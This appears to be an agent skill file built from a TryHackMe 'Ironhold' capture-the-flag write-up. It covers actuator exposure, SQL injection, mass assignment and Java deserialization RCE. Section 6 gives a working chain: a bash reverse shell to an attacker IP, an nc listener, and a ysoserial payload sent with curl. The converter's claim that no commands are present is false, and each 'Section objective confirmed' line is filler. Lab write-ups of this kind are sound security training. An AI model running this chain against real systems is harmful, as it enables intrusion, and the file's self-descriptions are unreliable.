---
id: challenge-ironhold-thm-writeup-7b11f9
name: Ironhold THM | Writeup
description: > Source: https://domoon.medium.com/ironhold-thm-writeup-9fd2d6dfd144 [Capture The Flag](https://translate.google.com/website?sl=auto&tl=en&hl=en&u=https://medium.com/tag/capture-the-flag?source%3Dpost_page---header_tags--9fd2d6dfd144------------------------------------------) [Tryhackme](https://translate.google.com/website?sl=auto&tl=en&hl=en&u=https://medium.com/tag/tryhackme?source%3Dpost_page---header_tags--9fd2d6dfd144------------------------------------------) [Tryhackme Walkthrough](https://translate.google.com/website?sl=auto&tl=en&hl=en&u=https://medium.com/tag/tryhackme-walkthrough?
category: web
triggers: [ironhold thm writeup, web, ironhold, thm, writeup]
tools: [curl]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: url-writeups4-2026-12-03-0996ea7c21cd
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Ironhold THM | Writeup

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `url-writeups4-2026-12-03-0996ea7c21cd.json` (`TECH-5D352D4C82F66448`)
**Source validation:** `imported`

## When to use

- Ironhold THM | Writeup
- web

## Steps

### 1. INITIAL ENTRY

We are given the leaked source code to inspect. The first thing to look for is the application configurations. Path: src/main/resources/application.properties A configuration that should only be made during development has been pushed to production. All management interfaces have been included using the wildcard, “*”, with only the _heapdump_ and _threaddump_ features being excluded. The management interfaces can be accessed through the _/actuator_ endpoint. Another configuration to take note of is the use of an in-memory database, _h2_. To view all the possible interfaces, head to http://<Target_IP>:8080/actuator. The interface we are most interested in is the _env_ interface to enumerate e

**Expected:** Section objective confirmed.

### 2. CLASSIC INJECTION

Full-stack frameworks like Spring Boot or Django for Python essentially eliminate SQL Injection entirely by making it dummy-proof through an ORM. Of course, these safeguards fail if you decide to execute a raw query. Inspecting the code for the _/inmates_ endpoints: Path: src/main/java/com/ironhold/controller/InmateController.java The _/inmates/search_ endpoint takes an optional parameter _q_ , which is then directly concatenated to an SQL query. This allows an attacker to inject arbitrary SQL statements via UNION-type queries to extract data. However, it is important to note that the columns we are going to be joining with are _id_ , _name_ ,__ and _block_ , which we cannot change. For a su

**Expected:** Section objective confirmed.

### 3. MASS ASSIGNMENT

If you inspect all the code for each of the application’s endpoints, only one stands out in that it directly maps to a model class. The profile update feature directly takes the posted content and maps that to the Staff class. Path: src/main/java/com/ironhold/controller/ProfileController.java If the attacker adds an extra role key-value to the post body, that will pass the conditional and update the current Staff object’s role attribute and save it. At the bottom of the definition of the Staff model, the model exposes that one possible value of role is “WARDEN”. Path: src/main/java/com/ironhold/model/Staff.java Heading to the _/profile_ endpoint, capturing the profile update request, and mod

**Expected:** Section objective confirmed.

### 4. RCE

With all endpoints beginning with _/admin_ opened up, we can head to the admin settings panel as defined in AdminController.java. Going to _/admin/settings_ : Press enter or click to view image in full size We see the bulk import and export feature we did not have access to before. Reading the code for the feature, the import feature takes in serialised data in base64 and creates a new object from the input. No verification or sanitisation is done. Upon calling readObject() on the newly created object, a suitable gadget chain can be executed to achieve RCE. Path: src/main/java/com/ironhold/controller/ImportExportController.java Press enter or click to view image in full size To generate a su

**Expected:** Section objective confirmed.

### 5. [Red-Team: Java Deserialization — From Discovery to Reverse Shell on Limited Environments By Ahmed Sherif & Francesco So

ysoserial jar:

**Expected:** Section objective confirmed.

### 6. [Release v0.0.6 · frohoff/ysoserial A proof-of-concept tool for generating payloads that exploit unsafe Java object dese

With that, we can generate our payload: CMD1: echo '/bin/bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1' | base64 CMD2: nc -nvlp 4444 CMD3: payload=$(java --add-opens=java.base/java.util=ALL-UNNAMED -jar ysoserial-all.jar CommonsCollections6 "bash -c {echo,<CMD1_OUTPUT>}|{base64,-d}|{bash,-i}" | base64 -w0) && curl -b 'JSESSIONID=<COOKIE>' -H 'Content-Type: text/plain' http://<TARGET_IP>:8080/admin/import -d $payload _Note: the — add-opens flag must be used due to newer Java versions_ Make sure to start a listener before CMD3, as the command sends the payload to the server immediately. Press enter or click to view image in full size With that, we get a shell as appuser. Searching for the flag u

**Expected:** Section objective confirmed.

### 7. EXTRA (UNINTENDED ALT)

The source code leaked a bunch of hints and alternatives to getting each flag. Looking at DataSeeder.java, which seeds the initial data for the application: Path: src/main/java/com/ironhold/seed/DataSeeder.java The first credentials are shown in plaintext and are valid. You need not go through the process of finding them through the env management interface. Press enter or click to view image in full size Press enter or click to view image in full size The above hints tell you where the second flag is located.

**Expected:** Section objective confirmed.

### 8. CONCLUSION

This room gives practical experience in white-box testing. Common misconfigurations and insecure implementations were a key part of this room. Overall, a very solid room for practising the skill of reading Java code and identifying vulnerable Java code. 🎊

**Expected:** Section objective confirmed.

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
